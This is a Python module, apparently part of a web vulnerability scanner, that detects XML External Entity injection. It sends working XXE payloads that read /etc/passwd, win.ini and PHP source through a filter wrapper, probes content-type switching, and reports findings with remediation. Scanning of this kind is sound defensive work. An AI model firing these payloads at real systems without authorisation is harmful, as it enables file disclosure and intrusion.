"""XML External Entity (XXE) Injection detection."""

import re
from typing import List
from urllib.parse import urlparse
from modules.base import BaseModule
from core.config import Finding


class XXEModule(BaseModule):
    name = "xxe"
    description = "XML External Entity Injection Detection"

    async def scan(self, url: str) -> List[Finding]:
        findings = []

        # Test POST endpoints that might accept XML
        finding = await self._test_xxe_post(url)
        if finding:
            findings.append(finding)

        # Check if XML content type is accepted
        ct_finding = await self._test_content_type_xxe(url)
        if ct_finding:
            findings.append(ct_finding)

        return findings

    async def _test_xxe_post(self, url: str) -> Finding | None:
        """Test POST endpoint for XXE."""
        rand = self._random_string(8)

        # XXE payloads
        xxe_payloads = [
            # Classic /etc/passwd
            {
                "body": f'<?xml version="1.0" encoding="UTF-8"?>'
                        f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                        f'<root><data>&xxe;</data></root>',
                "check": r"root:.*?:0:0:",
                "title": "XXE: Local File Read (Linux)",
            },
            # Windows
            {
                "body": f'<?xml version="1.0" encoding="UTF-8"?>'
                        f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>'
                        f'<root><data>&xxe;</data></root>',
                "check": r"for 16-bit app support",
                "title": "XXE: Local File Read (Windows)",
            },
            # Parameter entity
            {
                "body": f'<?xml version="1.0" encoding="UTF-8"?>'
                        f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">'
                        f'<!ENTITY test "%xxe;">]>'
                        f'<root><data>&test;</data></root>',
                "check": r"root:.*?:0:0:",
                "title": "XXE: Parameter Entity File Read",
            },
            # PHP expect wrapper
            {
                "body": f'<?xml version="1.0" encoding="UTF-8"?>'
                        f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>'
                        f'<root><data>&xxe;</data></root>',
                "check": r"[A-Za-z0-9+/=]{50,}",
                "title": "XXE: PHP Filter Wrapper",
            },
        ]

        content_types = [
            "application/xml",
            "text/xml",
            "application/soap+xml",
        ]

        for ct in content_types:
            for xxe in xxe_payloads:
                resp = await self.http.post(
                    url,
                    headers={"Content-Type": ct},
                    data=xxe["body"],
                )

                if resp.error:
                    continue

                if re.search(xxe["check"], resp.text):
                    return self._make_finding(
                        severity="critical",
                        title=xxe["title"],
                        url=url,
                        description="XML External Entity injection allows reading local files from the server. "
                                    "This can lead to sensitive data exposure, SSRF, and in some cases RCE.",
                        evidence=resp.text[:300],
                        payload=xxe["body"][:200],
                        remediation="Disable external entity processing in XML parsers. "
                                    "Use JSON instead of XML where possible. "
                                    "For Java: set XMLConstants.FEATURE_SECURE_PROCESSING.",
                        cwe="CWE-611",
                        owasp="A05:2025 Injection",
                        cvss=9.1,
                        references=[
                            "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
                        ],
                    )

                # Check for XML parsing errors (indicates XML is processed)
                xml_error_patterns = [
                    r"XML parsing error",
                    r"XMLSyntaxError",
                    r"SAXParseException",
                    r"lxml\.etree",
                    r"simplexml_load",
                    r"DOMDocument",
                    r"ENTITY.*not allowed",
                ]
                for pattern in xml_error_patterns:
                    if re.search(pattern, resp.text, re.IGNORECASE):
                        return self._make_finding(
                            severity="medium",
                            title="XXE: XML Parser Detected (Entity Restricted)",
                            url=url,
                            description="The endpoint processes XML input. While external entities appear "
                                        "restricted, the XML parser may still be vulnerable to other attacks.",
                            evidence=re.search(pattern, resp.text, re.IGNORECASE).group()[:100],
                            remediation="Ensure all XML entity processing is fully disabled.",
                            cwe="CWE-611",
                            owasp="A05:2025 Injection",
                            cvss=5.3,
                        )

        return None

    async def _test_content_type_xxe(self, url: str) -> Finding | None:
        """Test if endpoint accepts XML content type when it normally uses JSON."""
        # Send a normal request first
        resp = await self.http.get(url, cache=True)
        if resp.error:
            return None

        # If endpoint returns JSON, try sending XML
        if "json" in resp.content_type.lower():
            xxe_body = (
                '<?xml version="1.0" encoding="UTF-8"?>'
                '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
                '<root><data>&xxe;</data></root>'
            )

            resp2 = await self.http.post(
                url,
                headers={"Content-Type": "application/xml"},
                data=xxe_body,
            )

            if not resp2.error and re.search(r"root:.*?:0:0:", resp2.text):
                return self._make_finding(
                    severity="critical",
                    title="XXE via Content-Type Switching",
                    url=url,
                    description="The JSON endpoint also accepts XML input, enabling XXE attacks. "
                                "This is a common misconfiguration in frameworks that auto-detect content type.",
                    evidence=resp2.text[:200],
                    remediation="Explicitly validate Content-Type. Reject XML if not expected.",
                    cwe="CWE-611",
                    owasp="A05:2025 Injection",
                    cvss=9.1,
                )

        return None
